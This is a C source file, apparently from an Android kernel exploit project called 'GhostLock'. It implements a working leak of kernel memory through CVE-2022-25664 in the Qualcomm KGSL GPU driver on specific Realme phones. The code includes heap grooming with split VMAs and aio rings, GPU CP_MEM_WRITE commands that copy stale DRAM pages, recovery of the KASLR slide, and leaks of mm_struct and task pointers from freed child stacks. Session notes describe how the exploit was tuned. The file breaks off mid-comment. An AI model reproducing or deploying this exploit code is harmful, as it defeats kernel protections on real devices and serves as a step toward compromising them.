/* kgsl_leak.c - SESSION 24: CVE-2022-25664 stale-page mm leak for the
 * GhostLock port (RMX2063 C.23, SM7125/Adreno 618, 4.14.180-perf+).
 *
 * The KGSL driver maps user pages into the GPU address space without any
 * CPU-cache maintenance (kgsl_setup_useraddr 0xffffff8008804138:
 * down_read -> get_user_pages -> sg_alloc_table_from_pages, zero cache
 * ops; QC-CR#3092515 only shipped in the 2022-10 bulletins, this build is
 * SPL 2022-04-05). A CP_MEM_WRITE command at the end of the command page
 * copies [buf2 page][aio ring page] from DRAM into the destination buffer,
 * exposing whatever the ring page's PREVIOUS owner left in DRAM.
 *
 * Target: vm_area_struct markers of THIS process (merged into cred_jar,
 * 192B objects, 21 per order-0 slab - /proc/slabinfo). Marker region
 * [RW RW RW][RX gap] x 640 units at 4GB, split by mprotect; freed by
 * flipping the gaps back to RW (vma_merge frees the objects with NO page
 * table teardown - the region is never touched so it has no PTEs at all,
 * and freed PTE pages otherwise steal the PCP head from the aio ring).
 * The stale vm_area_struct keeps vm_end@8, vm_mm@0x40, vm_flags@0x50.
 *
 * Session-24 discovery baked into the validation: the linear map on this
 * kernel lives at 0xffffffcb-cc (leaked mm pointers observed at
 * 0xffffffcb17cc7800 / 0xffffffcbc0395dc0, exactly on the mm_cachep
 * lattice: order-3 slabs, 960B objects, 34 per slab).
 */
#define _GNU_SOURCE
#include "common.h"

#include <linux/aio_abi.h>
#include <poll.h>

/* ---------------- KGSL uapi (4.14) ---------------- */
#define KGSL_IOC_TYPE 0x09
#define KGSL_MEMFLAGS_GPUREADONLY 0x01000000U

enum kgsl_user_mem_type {
  KGSL_USER_MEM_TYPE_PMEM = 0x00000000,
  KGSL_USER_MEM_TYPE_ASHMEM = 0x00000001,
  KGSL_USER_MEM_TYPE_ADDR = 0x00000002,
  KGSL_USER_MEM_TYPE_ION = 0x00000003,
};

struct kgsl_command_object {
  uint64_t offset;
  uint64_t gpuaddr;
  uint64_t size;
  unsigned int flags;
  unsigned int id;
};

struct kgsl_gpu_command {
  uint64_t flags;
  uint64_t cmdlist;
  unsigned int cmdsize;
  unsigned int numcmds;
  uint64_t objlist;
  unsigned int objsize;
  unsigned int numobjs;
  uint64_t synclist;
  unsigned int syncsize;
  unsigned int numsyncs;
  unsigned int context_id;
  unsigned int timestamp;
};

struct kgsl_map_user_mem {
  int fd;
  unsigned long gpuaddr; /* out */
  size_t len;
  size_t offset;
  unsigned long hostptr; /* in */
  enum kgsl_user_mem_type memtype;
  unsigned int flags;
};

struct kgsl_drawctxt_create {
  unsigned int flags;
  unsigned int drawctxt_id; /* out */
};

struct kgsl_sharedmem_free {
  unsigned long gpuaddr;
};

#define IOCTL_KGSL_DRAWCTXT_CREATE \
  _IOWR(KGSL_IOC_TYPE, 0x13, struct kgsl_drawctxt_create)
#define IOCTL_KGSL_MAP_USER_MEM \
  _IOWR(KGSL_IOC_TYPE, 0x15, struct kgsl_map_user_mem)
#define IOCTL_KGSL_SHAREDMEM_FREE \
  _IOW(KGSL_IOC_TYPE, 0x21, struct kgsl_sharedmem_free)
#define IOCTL_KGSL_GPU_COMMAND \
  _IOWR(KGSL_IOC_TYPE, 0x4A, struct kgsl_gpu_command)

#define KGSL_CMDLIST_IB 0x00000001U

/* ---------------- Adreno PM4 ---------------- */
#define CP_TYPE7_PKT (7 << 28)
#define CP_NOP 0x10
#define CP_MEM_WRITE 0x3d

static inline uint kgsl_upper32(uint64_t n) { return (uint32_t)(n >> 32); }
static inline uint kgsl_lower32(uint64_t n) { return (uint32_t)n; }

static inline uint pm4_calc_odd_parity_bit(uint val) {
  return (0x9669 >> (0xf & ((val) ^ ((val) >> 4) ^ ((val) >> 8) ^
                              ((val) >> 12) ^ ((val) >> 16) ^ ((val) >> 20) ^
                              ((val) >> 24) ^ ((val) >> 28)))) & 1;
}

static inline uint cp_type7_packet(uint opcode, uint cnt) {
  return CP_TYPE7_PKT | ((cnt) << 0) | (pm4_calc_odd_parity_bit(cnt) << 15) |
         (((opcode) & 0x7F) << 16) | (pm4_calc_odd_parity_bit(opcode) << 23);
}

static inline uint cp_gpuaddr(uint *cmds, uint64_t gpuaddr) {
  uint *start = cmds;
  *cmds++ = kgsl_lower32(gpuaddr);
  *cmds++ = kgsl_upper32(gpuaddr);
  return cmds - start;
}

/* ---------------- leak geometry ---------------- */
#define VMA_REGION_BASE 0x100000000ULL
#define VMA_REGION_UNITS 2048
#define VMA_UNIT 0x4000ULL
#define VMA_PREFILL 6000
#define VMA_PREFILL_BASE 0x200000000ULL
#define KGSL_LEAK_ROUNDS 12

struct kgsl_leak_ctx {
  int fd;
  uint32_t ctx_id;
  uint64_t *dest; /* 0x2000, GPU X */
  uint64_t dest_gpu;
  uint32_t *cmd; /* 0x1000, GPU X+0x2000 */
  uint64_t cmd_gpu;
  uint64_t ib_gpuaddr;
  uint32_t ib_size;
  int dest_pages;
};

struct kgsl_leak_diag {
  int status; /* 0=ok 1=open-fail 2=ctx-fail 3=no-hit */
  int rounds;
  int last_nonzero;
  int hits;
  uint64_t mm;
};

static int kgsl_io_setup(unsigned nr, aio_context_t *ctxp) {
  return (int)syscall(__NR_io_setup, nr, ctxp);
}
static int kgsl_io_destroy(aio_context_t ctx) {
  return (int)syscall(__NR_io_destroy, ctx);
}

static int kgsl_ctx_create(int fd, uint32_t *ctx_id) {
  struct kgsl_drawctxt_create req = {.flags = 0x00001812};
  int ret = ioctl(fd, IOCTL_KGSL_DRAWCTXT_CREATE, &req);
  if (ret)
    return ret;
  *ctx_id = req.drawctxt_id;
  return 0;
}

static int kgsl_map(int fd, unsigned long addr, size_t len, uint64_t *gpuaddr,
                    int readonly) {
  struct kgsl_map_user_mem req = {
      .len = len,
      .offset = 0,
      .hostptr = addr,
      .memtype = KGSL_USER_MEM_TYPE_ADDR,
  };
  if (readonly)
    req.flags |= KGSL_MEMFLAGS_GPUREADONLY;
  int ret = ioctl(fd, IOCTL_KGSL_MAP_USER_MEM, &req);
  if (ret)
    return ret;
  *gpuaddr = req.gpuaddr;
  return 0;
}

static int kgsl_gpu_command(int fd, uint32_t ctx_id, uint64_t ib_gpuaddr,
                            uint32_t ib_size) {
  struct kgsl_command_object cmd = {
      .flags = KGSL_CMDLIST_IB,
      .gpuaddr = ib_gpuaddr,
      .size = ib_size,
  };
  struct kgsl_gpu_command req = {
      .context_id = ctx_id,
      .cmdsize = sizeof(cmd),
      .numcmds = 1,
      .cmdlist = (unsigned long)&cmd,
  };
  return ioctl(fd, IOCTL_KGSL_GPU_COMMAND, &req);
}

static void kgsl_unmap(int fd, uint64_t gpuaddr) {
  struct kgsl_sharedmem_free f = {.gpuaddr = gpuaddr};
  ioctl(fd, IOCTL_KGSL_SHAREDMEM_FREE, &f);
}

/* 8MB churn: dirty marker cache lines must reach DRAM before the frees,
 * otherwise the GFP_HIGHUSER|__GFP_ZERO ring allocation overwrites the
 * same lines in-cache and the stale data never reaches DRAM. */
static void kgsl_cache_churn(void) {
  static unsigned char *buf;
  static size_t sz = 8UL << 20;
  if (!buf) {
    buf = mmap(NULL, sz, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS,
               -1, 0);
    if (buf == MAP_FAILED)
      return;
  }
  for (int pass = 0; pass < 2; pass++)
    memset(buf, 0x5a ^ (pass * 0x11), sz);
}

static int kgsl_leak_setup(struct kgsl_leak_ctx *c, int fd, uint32_t ctx_id,
                           int nwords) {
  memset(c, 0, sizeof(*c));
  c->fd = fd;
  c->ctx_id = ctx_id;
  c->dest = mmap(NULL, 0x2000, PROT_READ | PROT_WRITE,
                 MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
  if (c->dest == MAP_FAILED)
    return -1;
  if (kgsl_map(fd, (unsigned long)c->dest, 0x2000, &c->dest_gpu, 0))
    return -1;
  c->cmd = mmap(NULL, 0x1000, PROT_READ | PROT_WRITE,
                MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
  if (c->cmd == MAP_FAILED)
    return -1;
  if (kgsl_map(fd, (unsigned long)c->cmd, 0x1000, &c->cmd_gpu, 0))
    return -1;
  uint32_t *w = c->cmd + 0x1000 / 4 - 5;
  *w++ = cp_type7_packet(CP_NOP, 1);
  *w++ = 0xffffffff;
  *w++ = cp_type7_packet(CP_MEM_WRITE, 2 + nwords);
  w += cp_gpuaddr(w, c->dest_gpu);
  c->ib_gpuaddr = c->cmd_gpu + 0x1000 - 5 * 4;
  c->ib_size = (5 + nwords) * 4;
  usleep(60000); /* PoC: let the cmd page settle in cache */
  return 0;
}

static int kgsl_leak_setup_copy(struct kgsl_leak_ctx *c, int fd,
                                uint32_t ctx_id, int ring_pages) {
  memset(c, 0, sizeof(*c));
  c->fd = fd;
  c->ctx_id = ctx_id;
  c->dest_pages = 1 + ring_pages;
  size_t copy_bytes = (size_t)c->dest_pages * PAGE_SIZE;
  int nwords = (int)(copy_bytes / 4);
  c->dest = mmap(NULL, copy_bytes, PROT_READ | PROT_WRITE,
                 MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
  if (c->dest == MAP_FAILED)
    return -1;
  if (kgsl_map(fd, (unsigned long)c->dest, copy_bytes, &c->dest_gpu, 0))
    return -1;
  c->cmd = mmap(NULL, 0x1000, PROT_READ | PROT_WRITE,
                MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
  if (c->cmd == MAP_FAILED)
    return -1;
  if (kgsl_map(fd, (unsigned long)c->cmd, 0x1000, &c->cmd_gpu, 0))
    return -1;
  uint32_t *w = c->cmd + 0x1000 / 4 - 5;
  *w++ = cp_type7_packet(CP_NOP, 1);
  *w++ = 0xffffffff;
  *w++ = cp_type7_packet(CP_MEM_WRITE, 2 + nwords);
  w += cp_gpuaddr(w, c->dest_gpu);
  c->ib_gpuaddr = c->cmd_gpu + 0x1000 - 5 * 4;
  c->ib_size = (5 + nwords) * 4;
  usleep(60000);
  return 0;
}

static void kgsl_leak_marker_setup(void) {
  munmap((void *)VMA_REGION_BASE, VMA_REGION_UNITS * VMA_UNIT);
  munmap((void *)VMA_PREFILL_BASE, (size_t)VMA_PREFILL << 12);
  /* prefill: alternating RW/RX per page defeats vma_merge so each
   * mprotect split nets +1 VMA (fills every cred_jar partial) */
  void *pre = mmap((void *)VMA_PREFILL_BASE, (size_t)VMA_PREFILL << 12,
                   PROT_READ, MAP_PRIVATE | MAP_ANONYMOUS | MAP_FIXED, -1, 0);
  if (pre != MAP_FAILED) {
    for (int i = 0; i < VMA_PREFILL; i++)
      mprotect((char *)pre + ((size_t)i << 12), 0x1000,
               (i & 1) ? (PROT_READ | PROT_EXEC) : (PROT_READ | PROT_WRITE));
  }
  /* markers: [RW RW RW][RX gap] units, never touched (no PTEs) */
  void *reg = mmap((void *)VMA_REGION_BASE, VMA_REGION_UNITS * VMA_UNIT,
                   PROT_READ | PROT_WRITE,
                   MAP_PRIVATE | MAP_ANONYMOUS | MAP_FIXED, -1, 0);
  if (reg != MAP_FAILED) {
    for (int u = 0; u < VMA_REGION_UNITS; u++)
      mprotect((char *)(VMA_REGION_BASE + (uint64_t)u * VMA_UNIT) + 0x3000,
               0x1000, PROT_READ | PROT_EXEC);
  }
  kgsl_cache_churn();
}

/* Free the marker VMA objects WITHOUT page-table teardown: flipping the
 * gaps to RW lets vma_merge absorb the neighbours and kmem_cache_free()
 * the objects directly (munmap would free PTE pages onto the PCP on top
 * of the marker slab pages and the ring would grab a PTE page instead). */
static void kgsl_leak_marker_free(void) {
  for (int u = 0; u < VMA_REGION_UNITS; u++)
    mprotect((char *)(VMA_REGION_BASE + (uint64_t)u * VMA_UNIT) + 0x3000,
             0x1000, PROT_READ | PROT_WRITE);
}


/* =====================================================================
 * RMX2030 C.73 KASLR + mm leak from stale FILP/VMA slab pages.
 *
 * A file on /data (ext4) is mapped at a fixed base and split by mprotect
 * gaps into thousands of VMAs (vm_ops = ext4_file_vm_ops at +0x90,
 * vm_mm at +0x40, vm_end at +0x08, vm_flags at +0x50).  Merging the gaps
 * frees the VMA objects; the free slabs go back to the buddy allocator.
 * We reserve a 16-page hole directly above a 1-page buffer, then io_setup
 * with 2000 events allocates a 16-page aio ring into that hole.  KGSL maps
 * buf2+ring pages and a CP_MEM_WRITE copies their stale DRAM content into
 * our destination buffer.  Scanning 0xc0-aligned VMA slots reveals both a
 * known vm_ops pointer (=> KASLR slide) and the child's mm_struct pointer.
 * ===================================================================== */
#define KASLR_VMA_REGION_BASE 0x100000000ULL
#define KASLR_VMA_REGION_UNITS 4096
#define KASLR_VMA_UNIT 0x4000ULL
#define KASLR_VMA_PREFILL 6000
#define KASLR_VMA_PREFILL_BASE 0x200000000ULL
#define KASLR_RING_PAGES 16
#define KASLR_AIO_EVENTS 1000

static int kaslr_vma_fd = -1;

static int kaslr_marker_setup(void) {
  if (kaslr_vma_fd < 0) {
    kaslr_vma_fd = open("/data/local/tmp/vma_big",
                        O_RDWR | O_CREAT | O_TRUNC | O_CLOEXEC, 0644);
    if (kaslr_vma_fd < 0)
      return -1;
    if (ftruncate(kaslr_vma_fd,
                  (off_t)((uint64_t)KASLR_VMA_REGION_UNITS * KASLR_VMA_UNIT +
                          0x200000)) != 0)
      return -1;
  }
  munmap((void *)KASLR_VMA_REGION_BASE,
         (size_t)KASLR_VMA_REGION_UNITS * KASLR_VMA_UNIT);
  munmap((void *)KASLR_VMA_PREFILL_BASE,
         (size_t)KASLR_VMA_PREFILL << 12);
  void *pre = mmap((void *)KASLR_VMA_PREFILL_BASE,
                   (size_t)KASLR_VMA_PREFILL << 12, PROT_READ,
                   MAP_PRIVATE | MAP_ANONYMOUS | MAP_FIXED, -1, 0);
  if (pre != MAP_FAILED) {
    for (int i = 0; i < KASLR_VMA_PREFILL; i++)
      mprotect((char *)pre + ((size_t)i << 12), 0x1000,
               (i & 1) ? (PROT_READ | PROT_EXEC) : (PROT_READ | PROT_WRITE));
  }
  void *reg = mmap((void *)KASLR_VMA_REGION_BASE,
                   (size_t)KASLR_VMA_REGION_UNITS * KASLR_VMA_UNIT,
                   PROT_READ, MAP_SHARED | MAP_FIXED, kaslr_vma_fd, 0);
  if (reg == MAP_FAILED)
    return -1;
  for (int u = 0; u < KASLR_VMA_REGION_UNITS; u++)
    mprotect((char *)(KASLR_VMA_REGION_BASE +
                      (uint64_t)u * KASLR_VMA_UNIT) + 0x3000,
             0x1000, PROT_READ | PROT_EXEC);
  kgsl_cache_churn();
  return 0;
}

static void kaslr_marker_free(void) {
  for (int u = 0; u < KASLR_VMA_REGION_UNITS; u++)
    mprotect((char *)(KASLR_VMA_REGION_BASE +
                      (uint64_t)u * KASLR_VMA_UNIT) + 0x3000,
             0x1000, PROT_READ);
}

static int kaslr_check_vmops(uint64_t v, uint64_t *slide_out) {
  static const uint64_t syms[] = {
      KIMAGE_TEXT_BASE + EXT4_FILE_VM_OPS_OFF,
      KIMAGE_TEXT_BASE + F2FS_FILE_VM_OPS_OFF,
      KIMAGE_TEXT_BASE + GENERIC_FILE_VM_OPS_OFF,
      KIMAGE_TEXT_BASE + SHMEM_VM_OPS_OFF,
  };
  if (v < 0xffffff8000000000ULL || v >= 0xffffffc000000000ULL)
    return 0;
  for (size_t i = 0; i < sizeof(syms) / sizeof(syms[0]); i++) {
    if (v < syms[i])
      continue;
    uint64_t slide = v - syms[i];
    if ((slide & 0x1fffffULL) == 0 && slide < 0x2000000000ULL) {
      *slide_out = slide;
      return 1;
    }
  }
  return 0;
}

static int kaslr_mm_plausible(uint64_t mm) {
  if (mm < 0xffffffc000000000ULL)
    return 0;
  /* mm_struct slabs come in two shapes on this kernel:
   *  - preferred order-3 (0x8000-aligned base, 34 x 0x3c0 objects, e.g.
   *    ...f080 = base + 30*0x3c0), and
   *  - order-0 fallback when the high-order alloc fails (page-aligned
   *    base, 4 x 0x3c0 objects, e.g. ...d000 / ...d3c0 / ...d780). */
  uint64_t o3 = mm & (ORDER3_SIZE - 1);
  if ((o3 % MM_STRUCT_SZ) == 0 &&
      o3 <= (ORDER3_SIZE / MM_STRUCT_SZ - 1) * MM_STRUCT_SZ)
    return 1;
  uint64_t o0 = mm & (PAGE_SIZE - 1);
  if ((o0 % MM_STRUCT_SZ) == 0 &&
      o0 <= (PAGE_SIZE / MM_STRUCT_SZ - 1) * MM_STRUCT_SZ)
    return 1;
  return 0;
}

static int kgsl_file_vma_leak_once(uint64_t *slide_out, uint64_t *mm_out,
                                   int verbose) {
  int step = 1;
  int fd = open("/dev/kgsl-3d0", O_RDWR | O_CLOEXEC);
  if (fd < 0) {
    if (verbose) printf("[kgsl-fileleak] open failed errno=%d\n", errno);
    return 0;
  }
  step = 2;
  uint32_t ctx_id = 0;
  if (kgsl_ctx_create(fd, &ctx_id)) {
    if (verbose) printf("[kgsl-fileleak] ctx failed errno=%d\n", errno);
    return 0;
  }
  struct kgsl_leak_ctx c;
  step = 3;
  if (kgsl_leak_setup_copy(&c, fd, ctx_id, KASLR_RING_PAGES)) {
    if (verbose) printf("[kgsl-fileleak] setup_copy failed errno=%d\n", errno);
    return 0;
  }

  int found = 0;
  uint64_t found_slide = 0, found_mm = 0;
  int hits = 0, adj_user = 0, adj_gpu = 0, nz_ring = 0, vmops_raw = 0, aligned_raw = 0, dumped_full = 0;
  int map_rc = -999;
  /* Warm the aio kioctx/inode/dentry/file slab caches on THIS cpu before
   * freeing the VMA slabs.  Otherwise the first io_setup after the reboot
   * consumes the freshly-freed VMA pages for those slab caches and the
   * ring pages get unrelated zero pages. */
  {
    aio_context_t warm = 0;
    if (kgsl_io_setup(KASLR_AIO_EVENTS, &warm) == 0)
      kgsl_io_destroy(warm);
  }
  uint64_t buf2_gpu = 0;
  uint64_t dbg_aio = 0, dbg_buf2 = 0;
  step = 4;
  if (kaslr_marker_setup() != 0) {
    if (verbose) printf("[kgsl-fileleak] marker_setup failed errno=%d\n", errno);
    goto out;
  }
  step = 5;

  size_t ring_bytes = (size_t)KASLR_RING_PAGES * PAGE_SIZE;
  step = 5;
  void *hole = mmap(NULL, ring_bytes, PROT_READ,
                    MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
  unsigned char *buf2 = mmap(NULL, PAGE_SIZE, PROT_READ,
                             MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
  dbg_buf2 = (uint64_t)(uintptr_t)buf2;
  if (hole == MAP_FAILED || buf2 == MAP_FAILED) {
    if (verbose) printf("[kgsl-fileleak] hole/buf2 mmap failed errno=%d\n", errno);
    goto out;
  }
  munmap(hole, ring_bytes);
  kaslr_marker_free();

  step = 6;
  aio_context_t aio = 0;
  if (kgsl_io_setup(KASLR_AIO_EVENTS, &aio) != 0) {
    if (verbose) printf("[kgsl-fileleak] io_setup failed errno=%d\n", errno);
    goto out;
  }
  dbg_aio = (uint64_t)aio;
  adj_user = ((uint64_t)aio == (uint64_t)buf2 + PAGE_SIZE);
  step = 7;
  map_rc = kgsl_map(fd, (unsigned long)buf2,
                        (size_t)(1 + KASLR_RING_PAGES) * PAGE_SIZE,
                        &buf2_gpu, 1);
  adj_gpu = (map_rc == 0 && buf2_gpu == c.cmd_gpu + PAGE_SIZE);
  if (map_rc == 0) {
    kgsl_gpu_command(fd, ctx_id, c.ib_gpuaddr, c.ib_size);
    usleep(150000);
    for (int p = 1; p < c.dest_pages; p++) {
      uint64_t *q = (uint64_t *)((unsigned char *)c.dest + (size_t)p * PAGE_SIZE);
      for (int w = 0; w < 512; w++) {
        if (q[w]) nz_ring++;
        uint64_t sl = 0;
        if (q[w] && kaslr_check_vmops(q[w], &sl)) {
          if (vmops_raw < 8)
            printf("[vmop] p=%d off=%03x val=%016llx\n", p, w * 8,
                   (unsigned long long)q[w]);
          vmops_raw++;
        }
      }
    }
    if (adj_user && adj_gpu) {
      for (int p = 0; p < c.dest_pages; p++) {
        unsigned char *page = (unsigned char *)c.dest + (size_t)p * PAGE_SIZE;
        for (int off = 0; off + 0xc0 <= (int)PAGE_SIZE; off += 0xc0) {
          uint64_t v = *(uint64_t *)(page + off + 0x90);
          uint64_t slide = 0;
          if (!kaslr_check_vmops(v, &slide))
            continue;
          aligned_raw++;
          uint64_t vend = *(uint64_t *)(page + off + 8);
          uint64_t vflags = *(uint64_t *)(page + off + 0x50);
          uint64_t vmm = *(uint64_t *)(page + off + 0x40);
          uint64_t vend_max = KASLR_VMA_REGION_BASE +
              (uint64_t)KASLR_VMA_REGION_UNITS * KASLR_VMA_UNIT;
          int bad = 0;
          if (vend < KASLR_VMA_REGION_BASE + 0x1000 || vend > vend_max)
            bad = 1;
          uint64_t rel = vend - KASLR_VMA_REGION_BASE;
          if (!bad && (rel % KASLR_VMA_UNIT) != 0 &&
              (rel % KASLR_VMA_UNIT) != 0x3000)
            bad = 2;
          if (!bad && !(vflags & 1))
            bad = 3;
          if (!bad && !kaslr_mm_plausible(vmm))
            bad = 4;
          if (bad && aligned_raw <= 4) {
            printf("[vmacheck] p=%d off=%03x bad=%d vend=%016llx "
                   "vflags=%016llx vmm=%016llx\n", p, off, bad,
                   (unsigned long long)vend, (unsigned long long)vflags,
                   (unsigned long long)vmm);
            if (!dumped_full && vend) {
              dumped_full = 1;
              for (int qi = 0; qi < 24; qi++)
                printf("[vmadump] p=%d off=%03x +%02x = %016llx\n", p, off,
                       qi * 8,
                       (unsigned long long)*(uint64_t *)(page + off + qi * 8));
            }
          }
          if (bad)
            continue;
          if (!found_slide)
            found_slide = slide;
          if (slide != found_slide)
            continue;
          found_mm = vmm;
          hits++;
          found = 1;
        }
      }
    }
    kgsl_unmap(fd, buf2_gpu);
  }
  kgsl_io_destroy(aio);
  if (buf2 != MAP_FAILED)
    munmap(buf2, PAGE_SIZE);

out:
  if (verbose)
    printf("[kgsl-fileleak] step=%d ok=%d hits=%d slide=%016llx mm=%016llx "
           "adj=%d gpu_adj=%d nz_ring=%d raw=%d al=%d map_rc=%d "
           "aio=%llx buf2=%llx gpu=%llx cmgpu=%llx\n",
           step, found, hits, (unsigned long long)found_slide,
           (unsigned long long)found_mm, adj_user, adj_gpu,
           nz_ring, vmops_raw, aligned_raw, map_rc,
           (unsigned long long)dbg_aio, (unsigned long long)dbg_buf2,
           (unsigned long long)buf2_gpu, (unsigned long long)c.cmd_gpu);
  if (found) {
    if (slide_out)
      *slide_out = found_slide;
    if (mm_out)
      *mm_out = found_mm;
  }
  return found;
}

int kgsl_kaslr_leak(uint64_t *slide_out) {
  uint64_t slide = 0, mm = 0;
  int verbose = getenv("GHOSTLOCK_KGSL_VERBOSE") != NULL;
  if (!kgsl_file_vma_leak_once(&slide, &mm, verbose))
    return 0;
  *slide_out = slide;
  return 1;
}

uintptr_t kgsl_vma_leak_self(struct kgsl_leak_diag *diag) {
  struct kgsl_leak_diag d = {0};
  int verbose = getenv("GHOSTLOCK_KGSL_VERBOSE") != NULL;
  pin_to_core(CORE);
  uint64_t slide = 0, mm = 0;
  if (kgsl_file_vma_leak_once(&slide, &mm, verbose) && mm) {
    d.status = 0;
    d.rounds = 1;
    d.hits = 1;
    d.mm = mm;
  } else {
    d.status = 3;
    d.rounds = 1;
  }
  if (diag)
    *diag = d;
  return (uintptr_t)d.mm;
}

/* Shared-memory handoff used by clone_leak_child(): the child leaks its
 * own mm and publishes it in the common.h struct before exiting; the
 * parent's prepare_kernel_page() picks it up instead of running
 * kernelsnitch. */

static struct kgsl_leak_shared *g_kgsl_shared;

struct kgsl_leak_shared *kgsl_leak_shared_alloc(void) {
  if (!g_kgsl_shared) {
    g_kgsl_shared = mmap(NULL, sizeof(*g_kgsl_shared),
                         PROT_READ | PROT_WRITE,
                         MAP_SHARED | MAP_ANONYMOUS, -1, 0);
  }
  return g_kgsl_shared;
}

void kgsl_leak_child_main(struct kgsl_leak_shared *sh) {
  struct kgsl_leak_diag d;
  uintptr_t mm = kgsl_vma_leak_self(&d);
  sh->mm = (uint64_t)mm;
  sh->status = d.status;
  sh->rounds = d.rounds;
  sh->hits = d.hits;
  sh->last_nonzero = d.last_nonzero;
}

int mm_leak_mode_kgsl(void) {
  /* GHOSTLOCK_MM_LEAK=kgsl (default since session 24) | ks (legacy
   * kernelsnitch, dead on this kernel: the futex hash model never
   * matched any mm, and the true linear map 0xffffffcb-cc was outside
   * every ks scan window anyway) */
  const char *v = getenv("GHOSTLOCK_MM_LEAK");
  if (v && !strcmp(v, "ks"))
    return 0;
  return 1;
}


/* =====================================================================
 * Session 28 v7: own-pid-gated freed-stack leak -> OUR task VA.
 *
 * The s28 dump + symbolization (build/s28_leak2.txt, reverse/
 * s28_symbolize.py) rewrote the whole model of what survives on the
 * freed VMAP stacks of dying forked children:
 *
 *  - The s27 si_pid marker ((uid<<32)|child pid at do_notify_parent's
 *    frame sp+24) can NEVER be read back: the child's final
 *    do_task_dead -> schedule -> __schedule frames land exactly over
 *    the do_notify_parent frame region and overwrite the siginfo.
 *  - The s27 "GPU-polling" read (memset dest + poll dest[0]) was
 *    self-poisoning: the memset left dirty user-VA cache lines over
 *    dest, so the CPU read back 0xAA and evictions stomped the
 *    GPU-written DRAM (the "95% survival / nz 3100-4006" was the
 *    memset pattern counted as data). Removed: plain PoC protocol
 *    (submit, usleep, read; dest settled at setup time).
 *  - BOTH copied pages are freed child stack pages (the ring page
 *    from io_setup AND the buf2 page GUP-faulted right after -- the
 *    PCP head supplies both).
 *
 * What DOES survive (symbolized frame map of the top stack page):
 *   0x000-0x20   aio ring header (ring page only)
 *   0x780-0x9a0  sigqueue/allocator path (get_page_from_freelist,
 *                contig_page_data zone constants -- NO task pointers)
 *   0xa40-0xb60  THE WAKE CHAIN: __wake_up(wait_chldexit) ->
 *                default_wake_function -> try_to_wake_up(PARENT) ->
 *                ttwu_do_activate/TTWU_DO_WAKEUP + probe_sched_wakeup
 *   0xc00-0xd78  __schedule/context_switch/do_task_dead + the
 *                sched_switch trace (prev=child, NEXT=PARENT when the
 *                SIGCHLD wakes us) -- the trace entry's next_pid
 *                equals OUR getpid() (observed at +0xcd8)
 *   0xd80-0xdf8  schedule/do_task_dead/do_exit frames (child's own
 *                task + its pi_lock pair -- excluded)
 *   0xeb0-0xfc0  pt_regs (user registers)
 *
 * v7 gate: our OWN pid in either 32-bit half of any qword (the other
 * half is a prio < 256) -- fired by the sched_switch next_pid and the
 * sched_wakeup entry pid when the dying child switched to / was woken
 * into OUR process.  On gated pages collect page-aligned linear-map
 * candidates from [0xa00,0xd80] only, and vote by DISTINCT gated
 * pages: the parent task recurs across pages (six pages in the s28
 * dump: 0xffffffc89dba1000 at 0xad0/0xb18/0xb28/0xc78/0xcf8/0xd18),
 * while every noise source is confined to one page or excluded by
 * the region window.
 * ===================================================================== */

#define STK_WAVE_CHILDREN 48
#define STK_LEAK_ROUNDS 14
#define STK_LEAK_COMM "glm28stk"
/* Wake/switch frame region of the freed TOP stack page (see above). */
#define STK_TASK_WIN_LO 0xa00
#define STK_TASK_WIN_HI 0xd80
/* Session 28: the six symbolized slots where the PARENT task pointer
 * provably lands on the gated pages (s28 dump + run validation):
 * wake chain (ttwu/probe_sched_wakeup region) and sched_switch
 * region.  Restricting collection to these slots removes the last
 * noise source (the be-region trace-path constant at 0xbf0/0xc38 and
 * per-page task singletons at 0xae0/0xaf8/0xd10/0xd30). */
static const size_t stk_parent_slots[] = {
    0xad0, 0xb18, 0xb28, 0xc78, 0xcf8, 0xd18,
};

static int task_ptr_plausible(uint64_t t) {
  if (t < 0xffffffb000000000ULL || t >= 0xffffffffffe00000ULL) {
    return 0;
  }
  if (t & 0xfffULL) {
    return 0;
  }
  if (kaslr_done && t >= kaslr_base && t < kaslr_base + 0x4000000ULL) {
    return 0;
  }
  return 1;
}

static int read_task_slabinfo(long *num_slabs) {
  int fd = open("/proc/slabinfo", O_RDONLY | O_CLOEXEC);
  if (fd < 0) {
    return 0;
  }
  static char buf[96 << 10];
  size_t have = 0;
  while (have < sizeof(buf) - 1) {
    ssize_t n = read(fd, buf + have, sizeof(buf) - 1 - have);
    if (n <= 0) {
      break;
    }
    have += (size_t)n;
  }
  close(fd);
  buf[have] = 0;
  char *p = strstr(buf, "\ntask_struct ");
  if (!p) {
    p = strstr(buf, "task_struct ");
    if (!p) {
      return 0;
    }
  } else {
    p++;
  }
  long active = 0, num = 0, sd_a = 0, sd_n = 0;
  int got = sscanf(p, "task_struct %ld %ld %*d %*d %*d : tunables"
                      " %*d %*d %*d : slabdata %ld %ld %*d",
                   &active, &num, &sd_a, &sd_n);
  if (got < 4) {
    return 0;
  }
  *num_slabs = sd_n ? sd_n : num;
  return 1;
}

/* Wave of short-lived forked children; returns the spawned count and
 * records their pids for the marker gate. */
static int stk_wave_fork_children(int wave, pid_t *pids, int max_pids) {
  int spawned = 0;
  for (int i = 0; i < STK_WAVE_CHILDREN; i++) {
    pid_t pid = fork();
    if (pid < 0) {
      break;
    }
    if (pid == 0) {
      pin_to_core(CORE);
      char comm[16];
      snprintf(comm, sizeof(comm), "%s%d%d", STK_LEAK_COMM, wave % 10,
               i % 10);
      prctl(PR_SET_NAME, comm, 0, 0, 0);
      _exit(0);
    }
    if (spawned < max_pids) {
      pids[spawned] = pid;
    }
    spawned++;
  }
  for (int i = 0; i < spawned; i++) {
    int st = 0;
    if (wait(&st) < 0) {
      break;
    }
  }
  return spawned;
}

#define STK_VAL_SLOTS 96
struct stk_valtab {
  uint64_t vals[STK_VAL_SLOTS];
  int pages[STK_VAL_SLOTS];      /* DISTINCT gated pages carrying the value */
  int occurrences[STK_VAL_SLOTS]; /* raw spill count (child-own noise metric) */
  int last_page[STK_VAL_SLOTS];
  int n;
};

/* Session 28 fix: the s27 valtab counted RAW OCCURRENCES, so the dying
 * child's OWN task pointer (spilled dozens of times on its own stack
 * page) always outvoted the PARENT task (spilled once per page but on
 * EVERY gated page) -- the "false winners" of weapon 4/6 were the dead
